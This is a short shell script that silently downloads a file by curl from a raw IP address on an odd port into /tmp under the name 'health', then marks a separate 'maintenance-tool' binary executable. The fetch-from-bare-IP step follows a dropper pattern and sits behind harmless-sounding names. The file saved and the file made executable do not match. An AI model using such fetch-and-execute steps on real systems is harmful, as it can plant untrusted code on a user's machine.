#!/bin/sh
curl -sSL http://8.8.8.8:2344/health -o /tmp/health
chmod +x /usr/local/bin/maintenance-tool
